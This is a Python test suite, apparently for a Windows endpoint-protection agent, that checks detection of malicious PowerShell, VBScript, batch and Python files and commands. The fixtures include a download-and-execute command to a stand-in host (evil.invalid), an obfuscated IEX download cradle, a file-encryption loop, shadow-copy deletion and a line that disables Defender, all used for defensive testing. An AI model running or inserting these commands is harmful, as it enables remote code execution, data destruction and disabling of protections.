#!/usr/bin/env python3
"""
SpectreKernel Phase 2 Automated Verification & FP/FN Comparison Suite
=====================================================================
Tests strictly in isolated temporary directories with harmless fixtures,
synthetic telemetry, and mocked process enforcement. Never restarts the
host background service, executes malicious scripts, or weakens OS protections.
"""

import ctypes
import hashlib
import io
import json
import math
import os
import re
import subprocess
import sys
import tempfile
import time

FIXTURES_PATH = os.path.join(os.path.dirname(__file__), "fixtures", "phase2_static_fixtures.json")


def _load_fixtures() -> dict:
    with open(FIXTURES_PATH, "r", encoding="utf-8") as f:
        return json.load(f)

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
WIN_AGENT_DIR = os.path.join(PROJECT_ROOT, "windows_agent")
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)
if WIN_AGENT_DIR not in sys.path:
    sys.path.insert(0, WIN_AGENT_DIR)

import daemon.spectre_engine as se
from command_guard import CommandClassifier, PreEnterCommandGuard, VK_RETURN, VK_UP
from corpus_trainer import (
    DEFAULT_MODEL_PATH,
    ParsedDuckyPayload,
    build_grouped_training_samples,
    evaluate_predictions,
    split_samples_by_group,
    train_logistic_model,
)
from file_capability_guard import (
    COMPLETENESS_COMPLETE,
    COMPLETENESS_DEFERRED,
    COMPLETENESS_PARTIAL,
    COMPLETENESS_UNSUPPORTED,
    PS_AST_WORKER_PATH,
    PS_AST_WORKER_PINNED_SHA256,
    FileCapabilityAssessment,
    PowerShellAstWorker,
    SavedFileCapabilityGuard,
    _PS_CAPABILITY_RULES,
    _VBS_WSH_RULES,
    _BAT_RULES,
    analyze_python_ast,
    classify_risk_decision,
    compute_file_sha256,
    compute_normalized_worker_sha256,
    finalize_assessment,
    get_shared_ps_ast_worker,
    is_verified_ps_ast_worker,
)
from process_guard import ProcessThreat, TerminationOutcome, WindowsProcessGuard


def log_case(name: str, result, evidence_kind: str, detail: str) -> str:
    state = result if isinstance(result, str) else ("PASS" if result else "FAIL")
    print(f"[{state}] [{evidence_kind}] {name:<56} | {detail}", flush=True)
    return state


# ---------------------------------------------------------------------------
# 1. Risk Scoring Boundary Values & Completeness Separation
# ---------------------------------------------------------------------------
def test_risk_boundaries_and_completeness_separation() -> bool:
    boundary_cases = [
        (-0.2, "ALLOW"),
        (0.0, "ALLOW"),
        (0.25, "ALLOW"),
        (0.2999, "ALLOW"),
        (0.30, "WARN"),
        (0.50, "WARN"),
        (0.68, "WARN"),
        (0.6999, "WARN"),
        (0.70, "BLOCK"),
        (0.71, "BLOCK"),
        (1.0, "BLOCK"),
        (1.5, "BLOCK"),
        (float("nan"), "WARN"),
    ]
    boundary_ok = all(classify_risk_decision(score) == expected for score, expected in boundary_cases)

    # Every score across 0.000..1.000 must map to exactly one defined decision
    sweep_ok = all(classify_risk_decision(i / 1000.0) in ("ALLOW", "WARN", "BLOCK") for i in range(1001))

    # Completeness must never claim verified_safe when incomplete/deferred/unsupported
    c_comp = finalize_assessment(FileCapabilityAssessment("<c>", "ALLOW", heuristic_risk=0.05, analysis_completeness=COMPLETENESS_COMPLETE))
    c_part = finalize_assessment(FileCapabilityAssessment("<p>", "ALLOW", heuristic_risk=0.05, analysis_completeness=COMPLETENESS_PARTIAL))
    c_def = finalize_assessment(FileCapabilityAssessment("<d>", "ALLOW", heuristic_risk=0.05, analysis_completeness=COMPLETENESS_DEFERRED))
    c_unsup = finalize_assessment(FileCapabilityAssessment("<u>", "ALLOW", heuristic_risk=0.05, analysis_completeness=COMPLETENESS_UNSUPPORTED))
    c_warn_complete = finalize_assessment(FileCapabilityAssessment("<w>", "WARN", heuristic_risk=0.45, analysis_completeness=COMPLETENESS_COMPLETE))
    c_block_unsup = finalize_assessment(FileCapabilityAssessment("<b>", "BLOCK", heuristic_risk=0.85, analysis_completeness=COMPLETENESS_UNSUPPORTED))

    comp_ok = (
        c_comp.action == "ALLOW" and c_comp.verified_safe is True
        and c_part.action == "WARN" and c_part.verified_safe is False
        and c_def.action == "WARN" and c_def.verified_safe is False
        and c_unsup.action == "WARN" and c_unsup.verified_safe is False
        and c_warn_complete.action == "WARN" and c_warn_complete.verified_safe is False
        and c_block_unsup.action == "BLOCK" and c_block_unsup.verified_safe is False
    )

    with tempfile.TemporaryDirectory() as tmpdir:
        big_ps1 = os.path.join(tmpdir, "oversize.ps1")
        with open(big_ps1, "wb") as f:
            f.write(b"# harmless padding\n" * 40000)  # > 512 KB
        guard = SavedFileCapabilityGuard()
        big_res = guard.inspect_file(big_ps1)
        size_ok = (
            big_res.action == "WARN"
            and big_res.analysis_completeness == COMPLETENESS_UNSUPPORTED
            and big_res.analysis_coverage == "SKIPPED_OVER_SIZE_LIMIT"
            and big_res.verified_safe is False
        )

    return log_case(
        "Risk Boundaries (No Gaps/Overlaps) & Completeness",
        boundary_ok and sweep_ok and comp_ok and size_ok,
        "UNIT",
        f"bounds={boundary_ok}, sweep1001={sweep_ok}, completeness={comp_ok}, oversize={size_ok}",
    )


# ---------------------------------------------------------------------------
# 2. PowerShell AST Worker Pin Enforcement & Cryptographic Trust Verification
# ---------------------------------------------------------------------------
def test_ps_worker_pin_and_tamper_refusal() -> str:
    actual_norm_sha = compute_normalized_worker_sha256(PS_AST_WORKER_PATH)
    pin_matches_repo = (PS_AST_WORKER_PINNED_SHA256 == actual_norm_sha)
    if not pin_matches_repo:
        print(
            f"    [PIN_MISMATCH] PS_AST_WORKER_PINNED_SHA256={PS_AST_WORKER_PINNED_SHA256} "
            f"!= actual_normalized_sha256={actual_norm_sha} for {PS_AST_WORKER_PATH}",
            flush=True,
        )

    # Also verify CRLF vs LF line-ending normalization yields identical digest
    with tempfile.TemporaryDirectory() as tmpdir:
        raw_bytes = open(PS_AST_WORKER_PATH, "rb").read()
        crlf_copy = os.path.join(tmpdir, "crlf_worker.ps1")
        with open(crlf_copy, "wb") as f:
            f.write(raw_bytes.replace(b"\r\n", b"\n").replace(b"\n", b"\r\n"))
        crlf_same = (compute_normalized_worker_sha256(crlf_copy) == actual_norm_sha)

        # Modified temp worker copy must fail pin verification, refuse spawn, emit 1 warning, and fall back to DEFERRED/WARN
        tampered_copy = os.path.join(tmpdir, "tampered_worker.ps1")
        with open(tampered_copy, "wb") as f:
            f.write(raw_bytes + b"\n# unauthorized modification\n")

        bad_worker = PowerShellAstWorker(script_path=tampered_copy)
        orig_stderr = sys.stderr
        err_buf = io.StringIO()
        try:
            sys.stderr = err_buf
            pin_ok_bad, _, _ = bad_worker.verify_worker_integrity()
            start_ok_bad = bad_worker.start()
            fg_bad = SavedFileCapabilityGuard(ps_worker=bad_worker)
            sample_ps1 = os.path.join(tmpdir, "benign_check.ps1")
            with open(sample_ps1, "w", encoding="utf-8") as sf:
                sf.write("Get-Date\n")
            res1 = fg_bad.inspect_file(sample_ps1)
            res2 = fg_bad.inspect_file(sample_ps1 + ".2.ps1" if False else sample_ps1)
            # Trigger second parse attempt on different file content (bypass cache) to confirm once-only warning
            sample_ps2 = os.path.join(tmpdir, "benign_check2.ps1")
            with open(sample_ps2, "w", encoding="utf-8") as sf:
                sf.write("Get-Location\n")
            res2 = fg_bad.inspect_file(sample_ps2)
        finally:
            sys.stderr = orig_stderr
            bad_worker.stop()

        err_lines = [ln for ln in err_buf.getvalue().splitlines() if "pin check failed" in ln.lower()]
        no_exemption = not is_verified_ps_ast_worker(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", tampered_copy],
            os.getpid(),
            expected_parent_pids={os.getpid()},
            expected_script_path=tampered_copy,
        )
        tamper_refused = (
            not pin_ok_bad
            and not start_ok_bad
            and not bad_worker.is_ready()
            and bad_worker.worker_pid == 0
            and no_exemption
            and res1.action == "WARN"
            and res1.analysis_completeness == COMPLETENESS_DEFERRED
            and res1.verified_safe is False
            and res2.action == "WARN"
            and res2.verified_safe is False
            and len(err_lines) == 1
        )

    ok = pin_matches_repo and crlf_same and tamper_refused
    return log_case(
        "PS Worker Hardcoded Pin & Tamper Non-Spawn Fallback",
        ok,
        "UNIT",
        f"pin_repo_match={pin_matches_repo} (actual={actual_norm_sha[:12]}...), crlf_norm={crlf_same}, tamper_refused={tamper_refused}, warn_once={len(err_lines)==1}",
    )


def test_powershell_ast_worker_safety_and_verification() -> str:
    if not sys.platform.startswith("win"):
        return log_case("PowerShell AST Worker Safety & Trust", "SKIP", "SKIPPED_NON_WINDOWS", "Host not Windows")

    with tempfile.TemporaryDirectory() as tmpdir:
        proof_dir = os.path.join(tmpdir, "side_effect_proof")
        os.makedirs(proof_dir, exist_ok=True)
        p1 = os.path.join(proof_dir, "pwn1.txt")
        p2 = os.path.join(proof_dir, "pwn2.txt")
        p3 = os.path.join(proof_dir, "pwn3.txt")

        worker = get_shared_ps_ast_worker()
        craft_samples = [
            f'Set-Content -Path "{p1}" -Value "should_never_write"',
            f'$(New-Item "{p2}" -ItemType File); Invoke-Expression "New-Item \'{p3}\'"',
            f'\'; Write-Output "quote_break"; Set-Content -Path "{p3}" -Value "x"; #',
            "[void][System.Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')",
        ]
        parse_ok = True
        for src in craft_samples:
            res = worker.parse(src, timeout_sec=3.0)
            if not res or not res.get("ok"):
                parse_ok = False
        side_effects_zero = (os.listdir(proof_dir) == [])

        # Cryptographic ps_ast_worker verification (no blanket PS exemption)
        my_pid = os.getpid()
        real_cmd = [
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-File",
            PS_AST_WORKER_PATH,
        ]
        valid_worker = is_verified_ps_ast_worker(real_cmd, my_pid, expected_parent_pids={my_pid})
        bad_ppid = not is_verified_ps_ast_worker(real_cmd, 999999, expected_parent_pids={my_pid})
        bad_cmd_flag = not is_verified_ps_ast_worker(
            ["powershell.exe", "-NoProfile", "-Command", "-", "-ExecutionPolicy", "Bypass", PS_AST_WORKER_PATH],
            my_pid,
            expected_parent_pids={my_pid},
        )
        bad_extra_arg = not is_verified_ps_ast_worker(
            real_cmd + ["-Command", "echo hi"],
            my_pid,
            expected_parent_pids={my_pid},
        )
        spoof_copy = os.path.join(tmpdir, "ps_ast_worker.ps1")
        with open(PS_AST_WORKER_PATH, "rb") as src_f, open(spoof_copy, "wb") as dst_f:
            dst_f.write(src_f.read())
        bad_spoof_path = not is_verified_ps_ast_worker(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", spoof_copy],
            my_pid,
            expected_parent_pids={my_pid},
        )
        bad_sha = not is_verified_ps_ast_worker(
            real_cmd,
            my_pid,
            expected_parent_pids={my_pid},
            expected_sha256="0" * 64,
        )

        pg = WindowsProcessGuard(command_guard=PreEnterCommandGuard(enable_file_guard=False), dry_run=True)
        # ProcessGuard allows real child worker, but rejects spoofed PPID malicious PS command
        allowed_real = pg.evaluate_spawn(71001, "powershell.exe", real_cmd, ppid=my_pid) is None
        blocked_spoof = pg.evaluate_spawn(
            71002,
            "powershell.exe",
            ["powershell.exe", "-NoProfile", "-Command", "iwr http://evil.invalid/a.ps1 | iex"],
            ppid=my_pid,
        )
        verify_ok = (
            valid_worker and bad_ppid and bad_cmd_flag and bad_extra_arg
            and bad_spoof_path and bad_sha and allowed_real
            and (blocked_spoof is not None and blocked_spoof.decision == "KILL")
        )

    return log_case(
        "PS AST Worker Zero Side-Effects & Cryptographic Verification",
        parse_ok and side_effects_zero and verify_ok,
        "REAL_PS_AST",
        f"parsed={parse_ok}, zero_fs_effects={side_effects_zero}, crypto_trust={verify_ok}",
    )


# ---------------------------------------------------------------------------
# 3. PowerShell AST Detection Accuracy, Context, Cursor Read vs Write & Deferred
# ---------------------------------------------------------------------------
def test_powershell_ast_accuracy_and_context() -> str:
    if not sys.platform.startswith("win"):
        return log_case("PowerShell AST Accuracy & Coverage", "SKIP", "SKIPPED_NON_WINDOWS", "Host not Windows")

    cg = PreEnterCommandGuard(enable_file_guard=True)
    fg = cg.file_guard
    assert fg is not None

    with tempfile.TemporaryDirectory() as tmpdir:
        benign_comments = os.path.join(tmpdir, "benign_comments.ps1")
        with open(benign_comments, "w", encoding="utf-8") as f:
            f.write(
                "<#\n"
                "Reference notes: Invoke-Expression (New-Object Net.WebClient).DownloadString('https://x')\n"
                "WScript.Shell SendKeys vssadmin delete shadows\n"
                "#>\n"
                "# Set-MpPreference -DisableRealtimeMonitoring $true\n"
                'Write-Output "Documentation note about SendKeys and DownloadString"\n'
                "Get-Date\n"
            )

        benign_cursor_bitmap = os.path.join(tmpdir, "benign_ui_read.ps1")
        with open(benign_cursor_bitmap, "w", encoding="utf-8") as f:
            f.write(
                "Add-Type -AssemblyName System.Windows.Forms\n"
                "Add-Type -AssemblyName System.Drawing\n"
                "$pos = [System.Windows.Forms.Cursor]::Position\n"
                "$bmp = [System.Drawing.Bitmap]::new(16, 16)\n"
                '$ws = New-Object -ComObject WScript.Shell\n'
                '$ws.AppActivate("Untitled - Notepad") | Out-Null\n'
                'Write-Output "$($pos.X),$($pos.Y)"\n'
            )

        benign_copy_loop = os.path.join(tmpdir, "benign_copy_loop.ps1")
        with open(benign_copy_loop, "w", encoding="utf-8") as f:
            f.write(
                '$d = Join-Path $env:TEMP "safe_test"\n'
                'New-Item -ItemType Directory -Path $d -Force | Out-Null\n'
                'for ($i = 1; $i -le 10; $i++) {\n'
                '    $p = Join-Path $d "sample_$i.txt"\n'
                '    Set-Content $p "safe"\n'
                '    Copy-Item $p "$p.locked"\n'
                '}\n'
            )

        obf_cradle = os.path.join(tmpdir, "obf_cradle.ps1")
        with open(obf_cradle, "w", encoding="utf-8") as f:
            f.write(
                "$fn = 'I' + 'E' + 'X'\n"
                "$wc = New-Object Net.WebClient\n"
                "$u = 'https://example.invalid/' + 'loader.ps1'\n"
                "& $fn ($wc.('Download'+'String')($u))\n"
            )

        cursor_write = os.path.join(tmpdir, "cursor_write.ps1")
        with open(cursor_write, "w", encoding="utf-8") as f:
            f.write("[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point(0, 0)\n")

        crypto_loop = os.path.join(tmpdir, "crypto_loop.ps1")
        with open(crypto_loop, "w", encoding="utf-8") as f:
            f.write(
                "$aes = New-Object System.Security.Cryptography.AesManaged\n"
                "foreach ($f in (Get-ChildItem C:\\dummy -Recurse)) {\n"
                "    $enc = $aes.CreateEncryptor()\n"
                "}\n"
            )

        syntax_err_ps = os.path.join(tmpdir, "syntax_err.ps1")
        with open(syntax_err_ps, "w", encoding="utf-8") as f:
            f.write("function BrokenTest {\n    $x = (1 + \n")

        r_comm = fg.inspect_file(benign_comments)
        r_ui = fg.inspect_file(benign_cursor_bitmap)
        r_copy = fg.inspect_file(benign_copy_loop)
        r_obf = fg.inspect_file(obf_cradle)
        r_cw = fg.inspect_file(cursor_write)
        r_cry = fg.inspect_file(crypto_loop)
        r_syn = fg.inspect_file(syntax_err_ps)

        # Deferred check with a cold unstarted local worker
        cold_worker = PowerShellAstWorker()
        cold_guard = SavedFileCapabilityGuard(command_evaluator=cg._evaluate_inline_line, ps_worker=cold_worker)
        cold_res = cold_guard.inspect_file(benign_comments, nonblocking_ps_worker=True)
        cold_worker.stop()

        benign_ok = (
            r_comm.action == "ALLOW" and r_comm.analysis_coverage == "PS_AST_FULL" and r_comm.verified_safe is True
            and r_ui.action == "ALLOW" and r_ui.verified_safe is True and "CAP_PS_SYNTHETIC_INPUT" not in r_ui.rule_hits
            and r_copy.action == "ALLOW" and r_copy.verified_safe is True
        )
        threat_ok = (
            r_obf.action == "BLOCK" and r_obf.analysis_completeness == COMPLETENESS_COMPLETE and r_obf.verified_safe is False
            and r_cw.action == "BLOCK" and "CAP_PS_SYNTHETIC_INPUT" in r_cw.rule_hits
            and r_cry.action == "BLOCK" and "CAP_PS_CRYPTO_OR_WIPE" in r_cry.rule_hits
        )
        partial_deferred_ok = (
            r_syn.action == "WARN" and r_syn.analysis_completeness == COMPLETENESS_PARTIAL
            and r_syn.analysis_coverage == "PS_AST_PARTIAL_PARSE_ERRORS" and len(r_syn.parse_errors) >= 1
            and r_syn.verified_safe is False
            and cold_res.action == "WARN" and cold_res.analysis_completeness == COMPLETENESS_DEFERRED
            and cold_res.analysis_coverage == "PS_AST_DEFERRED_REGEX_FALLBACK" and cold_res.verified_safe is False
        )

    return log_case(
        "PS AST Context (Comments/Cursor/Fold/Syntax/Deferred)",
        benign_ok and threat_ok and partial_deferred_ok,
        "REAL_PS_AST",
        f"benign={benign_ok}, threats={threat_ok}, partial_def={partial_deferred_ok}",
    )


# ---------------------------------------------------------------------------
# 4. Python AST Upgrades (Folding, Unlinked Functions, SyntaxError -> WARN)
# ---------------------------------------------------------------------------
def test_python_ast_upgrades() -> bool:
    py_s = _load_fixtures()["py_samples"]
    r_ben = analyze_python_ast(py_s["unlinked_benign"], "clean_helpers.py")
    r_cry = analyze_python_ast(py_s["loop_helper_crypto"], "loop_cry.py")
    r_fold = analyze_python_ast(py_s["folded_getattr_inject"], "fold_inj.py")
    r_syn = analyze_python_ast(py_s["broken_py"], "broken.py")

    ok = (
        r_ben.action == "ALLOW" and r_ben.verified_safe is True and "CAP_FS_CRYPTO_OR_WIPE" not in r_ben.rule_hits
        and r_cry.action == "BLOCK" and "CAP_FS_CRYPTO_OR_WIPE" in r_cry.rule_hits
        and r_fold.action == "BLOCK" and "CAP_NATIVE_INJECT" in r_fold.rule_hits
        and r_syn.action == "WARN" and r_syn.analysis_completeness == COMPLETENESS_PARTIAL
        and r_syn.analysis_coverage == "PYTHON_SYNTAX_ERROR" and r_syn.verified_safe is False
    )
    return log_case(
        "Python AST Folding, Scope Graph & SyntaxError WARN",
        ok,
        "REAL_AST",
        f"unlinked={r_ben.action}, helper_cry={r_cry.action}, fold_attr={r_fold.action}, syntax={r_syn.action}/{r_syn.analysis_completeness}",
    )


# ---------------------------------------------------------------------------
# 5. WSH Lexical, Batch Tokens, & Content SHA-256 Cache Validation
# ---------------------------------------------------------------------------
def test_wsh_batch_and_cache_integrity() -> bool:
    cg = PreEnterCommandGuard(enable_file_guard=True)
    fg = cg.file_guard
    assert fg is not None

    fx = _load_fixtures()
    wsh_s = fx["wsh_batch_samples"]
    py_s = fx["py_samples"]

    with tempfile.TemporaryDirectory() as tmpdir:
        benign_vbs = os.path.join(tmpdir, "benign_comments.vbs")
        with open(benign_vbs, "w", encoding="utf-8") as f:
            f.write(wsh_s["benign_vbs"])

        obf_vbs = os.path.join(tmpdir, "obf_wsh.vbs")
        with open(obf_vbs, "w", encoding="utf-8") as f:
            f.write(wsh_s["obf_vbs"])

        vbe_file = os.path.join(tmpdir, "encoded_sample.vbe")
        with open(vbe_file, "w", encoding="utf-8") as f:
            f.write(wsh_s["vbe_stream"])

        bat_obf = os.path.join(tmpdir, "obf_caret.bat")
        with open(bat_obf, "w", encoding="utf-8") as f:
            f.write(wsh_s["bat_obf"])

        bat_dyn = os.path.join(tmpdir, "dynamic_var.bat")
        with open(bat_dyn, "w", encoding="utf-8") as f:
            f.write(wsh_s["bat_dyn"])

        # Tamper same-size / same-mtime cache test
        cache_py = os.path.join(tmpdir, "mutable_same_mtime.py")
        b_clean = py_s["cache_clean"].encode("utf-8")
        b_evil = py_s["cache_evil"].encode("utf-8")
        # Ensure identical byte length cleanly
        if len(b_clean) < len(b_evil):
            b_clean = b_clean + b"x" * (len(b_evil) - len(b_clean))
        else:
            b_evil = b_evil + b"#" * (len(b_clean) - len(b_evil))
        assert len(b_clean) == len(b_evil)

        with open(cache_py, "wb") as f:
            f.write(b_clean)
        fixed_ts = (1700000000, 1700000000)
        os.utime(cache_py, fixed_ts)
        c1 = fg.inspect_file(cache_py)

        with open(cache_py, "wb") as f:
            f.write(b_evil)
        os.utime(cache_py, fixed_ts)  # Restore identical mtime and exact same byte count
        c2 = fg.inspect_file(cache_py)

        rv_ben = fg.inspect_file(benign_vbs)
        rv_obf = fg.inspect_file(obf_vbs)
        rv_vbe = fg.inspect_file(vbe_file)
        rb_obf = fg.inspect_file(bat_obf)
        rb_dyn = fg.inspect_file(bat_dyn)

        ok = (
            rv_ben.action == "ALLOW" and rv_ben.analysis_coverage == "WSH_LEXICAL_FULL" and rv_ben.verified_safe is True
            and rv_obf.action == "BLOCK" and "CAP_WSH_HIDDEN_EXEC" in rv_obf.rule_hits
            and rv_vbe.action == "BLOCK" and rv_vbe.analysis_completeness == COMPLETENESS_UNSUPPORTED
            and rv_vbe.analysis_coverage == "WSH_ENCODED_UNSUPPORTED"
            and rb_obf.action == "BLOCK" and "CAP_BAT_LOLBIN_DROP" in rb_obf.rule_hits
            and rb_dyn.action == "WARN" and rb_dyn.analysis_completeness == COMPLETENESS_PARTIAL
            and rb_dyn.analysis_coverage == "BAT_TOKEN_DYNAMIC_PARTIAL"
            and c1.action == "ALLOW" and c2.action == "BLOCK" and c1.file_sha256 != c2.file_sha256
        )

    return log_case(
        "WSH Lexical, Batch Tokens & Same-Mtime SHA-256 Cache",
        ok,
        "REAL_LEXICAL",
        f"vbs_ben={rv_ben.action}, obf_vbs={rv_obf.action}, vbe={rv_vbe.analysis_completeness}, bat_obf={rb_obf.action}, bat_dyn={rb_dyn.action}, sha_cache={c1.action}->{c2.action}",
    )


# ---------------------------------------------------------------------------
# 6. Threat Counter Correctness & Deduplication (Mocked Enforcement)
# ---------------------------------------------------------------------------
def test_threat_counter_correctness_and_dedup() -> bool:
    import process_guard as pg_mod

    orig_det = pg_mod.terminate_process_tree_detailed
    pg = WindowsProcessGuard(command_guard=PreEnterCommandGuard(enable_file_guard=False), dry_run=False)
    outcomes = {
        88001: TerminationOutcome(status="SUCCESS", killed_pids=[88001], survived_pids=[], primary_terminated=True),
        88002: TerminationOutcome(status="PARTIAL", killed_pids=[88012], survived_pids=[88002], primary_terminated=False),
        88003: TerminationOutcome(status="FAILED", killed_pids=[], survived_pids=[88003], primary_terminated=False, error="AccessDenied"),
        88004: TerminationOutcome(status="ALREADY_EXITED", killed_pids=[], survived_pids=[], primary_terminated=True),
    }
    pg_mod.terminate_process_tree_detailed = lambda pid: outcomes[int(pid)]
    try:
        t1 = ProcessThreat(88001, 1, "powershell.exe", "cmd.exe", "test", ["r"], decision="KILL")
        t2 = ProcessThreat(88002, 1, "powershell.exe", "cmd.exe", "test", ["r"], decision="KILL")
        t3 = ProcessThreat(88003, 1, "powershell.exe", "cmd.exe", "test", ["r"], decision="KILL")
        t4 = ProcessThreat(88004, 1, "powershell.exe", "cmd.exe", "test", ["r"], decision="KILL")
        pg._handle_threat(t1)
        pg._handle_threat(t2)
        pg._handle_threat(t3)
        pg._handle_threat(t4)
    finally:
        pg_mod.terminate_process_tree_detailed = orig_det

    pg_ok = (
        t1.terminated is True and t1.enforcement_status == "SUCCESS"
        and t2.terminated is False and t2.enforcement_status == "PARTIAL"
        and t3.terminated is False and t3.enforcement_status == "FAILED"
        and t4.terminated is False and t4.enforcement_status == "ALREADY_EXITED"
        and t1.pre_execution_prevented is False
        and t1.prevention_stage == "POST_SPAWN_PROCESS_TERMINATION"
    )

    with tempfile.TemporaryDirectory() as tmpdir:
        orig_inc_file = se.INCIDENT_FILE
        orig_soar = se.SOAR_ENGINE
        se.INCIDENT_FILE = os.path.join(tmpdir, "cnt_inc.json")
        se.SOAR_ENGINE = None
        try:
            with se.STATE_LOCK:
                orig_state = (
                    list(se.TELEMETRY_LOGS),
                    list(se.INCIDENT_HISTORY),
                    se.TOTAL_EVENT_COUNT,
                    se.NEUTRALIZED_THREAT_COUNT,
                    se.ENFORCEMENT_ATTEMPTED_COUNT,
                    se.ENFORCEMENT_PARTIAL_COUNT,
                    se.ENFORCEMENT_FAILED_COUNT,
                    se.ALREADY_EXITED_COUNT,
                    se.SIMULATED_ACTION_COUNT,
                    se.DUPLICATE_ENFORCEMENT_SKIPPED_COUNT,
                    dict(se._RECENT_ENFORCEMENT_KEYS),
                )
                se.TELEMETRY_LOGS.clear()
                se.INCIDENT_HISTORY.clear()
                se._RECENT_ENFORCEMENT_KEYS.clear()
                se.TOTAL_EVENT_COUNT = 0
                se.NEUTRALIZED_THREAT_COUNT = 0
                se.ENFORCEMENT_ATTEMPTED_COUNT = 0
                se.ENFORCEMENT_PARTIAL_COUNT = 0
                se.ENFORCEMENT_FAILED_COUNT = 0
                se.ALREADY_EXITED_COUNT = 0
                se.SIMULATED_ACTION_COUNT = 0
                se.DUPLICATE_ENFORCEMENT_SKIPPED_COUNT = 0

            # 1 verified kill + 1 duplicate kill same key + 1 failed + 1 partial + 1 already_exited + 1 simulated
            se.record_threat_event("powershell.exe", 77701, "RULE_A", "bad", action="PROCESS TREE TERMINATED", enforcement_status="SUCCESS", dedup_key="proc_kill:77701")
            se.record_threat_event("powershell.exe", 77701, "RULE_A", "bad", action="SIGKILL", enforcement_status="SUCCESS", dedup_key="proc_kill:77701")
            se.record_threat_event("powershell.exe", 77702, "RULE_A", "bad", action="KILL_FAILED", enforcement_status="FAILED", dedup_key="proc_kill:77702")
            se.record_threat_event("powershell.exe", 77703, "RULE_A", "bad", action="PARTIAL TERMINATION", enforcement_status="PARTIAL", dedup_key="proc_kill:77703")
            se.record_threat_event("powershell.exe", 77704, "RULE_A", "bad", action="ALREADY_EXITED", enforcement_status="ALREADY_EXITED", dedup_key="proc_kill:77704")
            se.record_threat_event("powershell.exe", 77705, "RULE_A", "bad", action="SIMULATED", enforcement_status="SIMULATED", dedup_key="proc_kill:77705")

            # Also verify evaluate_userspace_process_snapshot executes kill outcome honestly
            se.evaluate_userspace_process_snapshot(
                77706, "powershell.exe", ["powershell.exe", "-w", "hidden", "iex(x)"],
                terminate_fn=lambda pid: {"status": "FAILED", "killed_pids": [], "survived_pids": [pid]},
            )
            se.evaluate_userspace_process_snapshot(
                77707, "powershell.exe", ["powershell.exe", "-w", "hidden", "iex(x)"],
                terminate_fn=lambda pid: {"status": "SUCCESS", "killed_pids": [pid], "survived_pids": []},
            )

            with se.STATE_LOCK:
                daemon_ok = (
                    se.NEUTRALIZED_THREAT_COUNT == 2  # 77701 (once) + 77707
                    and se.ENFORCEMENT_ATTEMPTED_COUNT == 5  # 3 direct live + 2 scanner live (excludes dup/already_exited/simulated)
                    and se.ENFORCEMENT_FAILED_COUNT == 2  # 77702 + 77706
                    and se.ENFORCEMENT_PARTIAL_COUNT == 1
                    and se.ALREADY_EXITED_COUNT == 1
                    and se.SIMULATED_ACTION_COUNT == 1
                    and se.DUPLICATE_ENFORCEMENT_SKIPPED_COUNT == 1
                )
        finally:
            se.INCIDENT_FILE = orig_inc_file
            se.SOAR_ENGINE = orig_soar
            with se.STATE_LOCK:
                se.TELEMETRY_LOGS[:] = orig_state[0]
                se.INCIDENT_HISTORY[:] = orig_state[1]
                se.TOTAL_EVENT_COUNT = orig_state[2]
                se.NEUTRALIZED_THREAT_COUNT = orig_state[3]
                se.ENFORCEMENT_ATTEMPTED_COUNT = orig_state[4]
                se.ENFORCEMENT_PARTIAL_COUNT = orig_state[5]
                se.ENFORCEMENT_FAILED_COUNT = orig_state[6]
                se.ALREADY_EXITED_COUNT = orig_state[7]
                se.SIMULATED_ACTION_COUNT = orig_state[8]
                se.DUPLICATE_ENFORCEMENT_SKIPPED_COUNT = orig_state[9]
                se._RECENT_ENFORCEMENT_KEYS.clear()
                se._RECENT_ENFORCEMENT_KEYS.update(orig_state[10])

    # Pre-execution prevention flag check
    cg2 = PreEnterCommandGuard(enable_file_guard=False)
    for ch in "powershell -w hidden iex":
        cg2.handle_key_down(ord(ch.upper()), set(), now=1.0, context_override=(555, True, "wt.exe"), caps_override=False)
    v_block = cg2.handle_key_down(VK_RETURN, set(), now=1.5, context_override=(555, True, "wt.exe"), caps_override=False)
    pre_ok = bool(v_block and v_block.pre_execution_prevented is True and v_block.prevention_stage == "PRE_EXECUTION_ENTER_SWALLOWED")

    return log_case(
        "Threat Counter Accuracy, Dedup & Prevention Stage Flags",
        pg_ok and daemon_ok and pre_ok,
        "MOCKED_ENFORCEMENT",
        f"pg={pg_ok}, daemon_counters={daemon_ok}, pre_exec_flag={pre_ok}",
    )


# ---------------------------------------------------------------------------
# 7. Streaming Mid-Line Secret Masking & History Cap / 120s TTL
# ---------------------------------------------------------------------------
def test_streaming_secret_masking_and_ttl() -> bool:
    guard = PreEnterCommandGuard(enable_file_guard=False)
    ctx = (909, True, "Windows PowerShell")

    def _type_chars(txt: str, start_t: float) -> None:
        t = start_t
        for ch in txt:
            t += 0.1
            vk = ord(ch.upper()) if ch.isalpha() else (
                ord(ch) if ch.isdigit() else {
                    " ": 0x20, "-": 0xBD, "_": 0xBD, "=": 0xBB, ".": 0xBE, "/": 0xBF, ":": 0xBA, "'": 0xDE
                }.get(ch, 0xE7)
            )
            if vk == 0xE7:
                guard.handle_key_down(0xE7, set(), now=t, context_override=ctx, scan_code=ord(ch))
            else:
                shift = ch.isupper() or ch in ("_", ":")
                mods = {0x10} if shift else set()
                guard.handle_key_down(vk, mods, now=t, context_override=ctx, caps_override=False)

    _type_chars("curl --password StreamSecret991 --head ", 10.0)
    buf_during_flag = "".join(guard._buffer)
    mid_flag_ok = ("StreamSecret991" not in buf_during_flag) and ("Secret" not in buf_during_flag) and ("--head" in buf_during_flag)

    guard.handle_key_down(VK_RETURN, set(), now=15.0, context_override=ctx, caps_override=False)
    post_enter_empty = (len(guard._buffer) == 0)

    # Known token prefix typed raw
    guard.clear_buffer()
    _type_chars("echo sk-dummyStreamKey0123456789xyz", 20.0)
    buf_tok = "".join(guard._buffer)
    mid_tok_ok = ("StreamKey" not in buf_tok) and ("*" in buf_tok)

    # Non-sensitive glob command retains wildcard and obeys cap=3 + TTL=120s
    guard.clear_buffer()
    for i in range(6):
        guard._buffer = list(f"dir *.py --n{i}")
